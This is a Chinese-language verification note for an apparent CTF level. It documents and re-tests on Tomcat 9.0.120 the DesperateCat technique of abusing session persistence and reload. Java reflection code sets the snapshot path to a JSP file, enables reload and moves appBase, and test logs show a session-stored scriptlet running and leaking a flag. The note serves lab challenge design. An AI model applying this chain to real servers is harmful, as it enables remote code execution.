# 会话持久化与 reload 机制取证（22 关依据）

检索/实测日期：2026-12-08（本机 UTC）。环境：`tomcat:9.0-jdk17-temurin`（Apache Tomcat/9.0.120），宿主 Linux，容器内 root。所有结果来自本机临时容器，测后容器已删除。

## 1. 来源回访

| 来源 | 地址 | 取得情况 |
|---|---|---|
| DesperateCat 思路（RWCTF 4th） | http://hackerqwq.github.io/2023/02/23/Despercate-Cat-%E5%B8%A6%E6%9D%A5%E7%9A%84Tomcat%E5%88%A9%E7%94%A8%E6%80%9D%E8%B7%AF/ | 原文 HTML 151 832 字节已保存并抽取正文；关键三段见下 |

原文关键表述（直引，未改写）：

- “在 Tomcat 中为了 Session 数据持久化，会在 Catalina 退出或者 reload 时在 `\work\Catalina\域名\应用名\SESSIONS.ser` 中存储 Session 中的数据，在 Catalina/reload 时，遍历加载各个应用的 SESSIONS.ser 文件。SESSIONS.ser 是默认的 SESSION 持久化文件名，可以在 conf/context.xml 文件中设置”。
- reload 触发条件两条：“`reloadable` 设置为 true”“`modified()` 方法返回为 true”；`modified()` 在看 “/WEB-INF/classes/ 下 class 文件 lastModified 时间改变” 与 “/WEB-INF/lib 下的 jar 包有新增、删除、修改”。
- 失败留存的注意点（原文）：“当 Context reload 时，尽管确实会将我们构造的 Session 里的恶意数据写到本地 JSP，但由于我们写入的 Jar 文件不合法（前后存在脏数据），应用 Context 会 reload 失败，导致部署的这整个应用直接 404 无法访问！因此需要修改 appBase”——这正是本关“三条件”里 appBase 的来由。

## 2. 本机实测（Tomcat 9.0.120）

测试应用：`webapps/probe`（含 `Cfg` servlet 与 `WEB-INF/web.xml`）。`Cfg` 通过反射取到本应用的 `org.apache.catalina.core.StandardContext`：

```java
Object acf = getServletContext();
Field f1 = acf.getClass().getDeclaredField("context"); f1.setAccessible(true);   // ApplicationContextFacade -> ApplicationContext
Object appCtx = f1.get(acf);
Field f2 = appCtx.getClass().getDeclaredField("context"); f2.setAccessible(true); // ApplicationContext -> StandardContext
Context ctx = (Context) f2.get(appCtx);
((StandardManager) ctx.getManager()).setPathname("/tmp/t22snap/sessions/session.jsp");
ctx.setReloadable(true);
((Host) ctx.getParent()).setAppBase("/tmp/t22snap");
req.getSession().setAttribute("diag", payload);   // payload 里带 <% ... %> 与对 /tmp/flag 的读取
```

容器启动时 `conf/context.xml` 只有 `<Context/>`，**没有** Manager 元素、reloadable 默认 false：所有条件都是运行时设置，不存在启动配置兜底。

### 2.1 默认值与运行时赋值

```
GET /probe/cfg
ctx=/probe reloadable=false pathname=SESSIONS.ser

GET /probe/cfg?p=/tmp/t22snap/sessions/session.jsp
ctx=/probe reloadable=false pathname=SESSIONS.ser
pathname ok -> /tmp/t22snap/sessions/session.jsp
```

### 2.2 条件一：reloadable=false 时不触发 reload

```
GET /probe/cfg?r=false            -> reloadable -> false
向 WEB-INF/lib 放入非法 jar（内容 "bad one"）后等待 26 秒
/sessions 目录: total 0          （无快照文件）
GET /probe/cfg                  -> probe=200   （应用未 reload，仍存活）
```

### 2.3 条件二 + 条件三 + 失败 reload：快照留存并可 Web 访问

```
GET /probe/cfg?r=true&d=/tmp/t22snap
reloadable -> true
appBase ok -> /tmp/t22snap

再向 WEB-INF/lib 放入第二个非法 jar（"bad two"），等待 26 秒
/tmp/t22snap/sessions: -rw-r----- root root 421 session.jsp
GET /probe/cfg              -> probe=404     （reload 失败，本应用不可用，与来源描述一致）
GET /sessions/session.jsp   -> 200，响应体为序列化字节 + 追加输出 LEAK[flag{exp22}]
```

关键点：
1. `Host.setAppBase` 在运行期生效，Host 的后台扫描把 `/tmp/t22snap/sessions` 部署成 context `/sessions`（无需重启）。
2. `SESSIONS.ser` 里是 Java 序列化流；属性值以 modified UTF-8 写出，`<% ... %>` 的字节原样落在文件里。文件被当 JSP 请求时，Jasper 按 ISO-8859-1 读模板文本：序列化头等字节作为模板文本输出，`<% ... %>` 之间被当脚本编译执行，因此 payload 真的执行了（响应里的 `LEAK[flag{exp22}]` 是执行结果，不是文件里的字面量）。
3. 快照文件在 reload **成功**时会被读回并删除（StandardManager.load 后删除文件）；只有 reload 失败（`WEB-INF/lib` 里存在非法 jar，`java.util.zip.ZipException: zip END header not found` 导致 context start 失败）时文件才留存。这是来源原文提到的前提，本关按此实现并在 WP 里写明。

### 2.4 正常路径（reload 成功）

放入合法 jar（zip 内容）触发 reload：

```
INFO WebappClassLoaderBase.modified One or more JARs have been added to the web application [/probe]
INFO StandardContext.reload Reloading Context with name [/probe] has started
INFO StandardContext.reload Reloading Context with name [/probe] is completed
```

reload 完成后 `/sessions/session.jsp` 不存在（被读回后删除），应用 200，会话仍在。这就是本关“刷新应用后会话恢复”的正常业务依据。

## 3. 证据边界

- **来源是 CTF 题解（W 级）**，不是 Tomcat 官方文档；三条件的名称与机制与原文一致，行为在本机 Tomcat 9.0.120 上重新实测。
- 原文运行在 Tomcat 8（Windows），本机实测在 Tomcat 9.0.120/Linux；`#`、`reloadable`、`pathname`、`appBase` 的行为一致，但**不宣称逐字节复现原题**。
- 未测试：`PersistentManager`、`DeltaManager`（集群）、Tomcat 10（Jakarta 命名空间）下的同类行为。
- 本关不涉及反序列化 gadget：快照被当作 JSP 编译执行，而不是“读回时反序列化触发 gadget”。这一点与部分二手描述不同，WP 里已按本机实测写明。
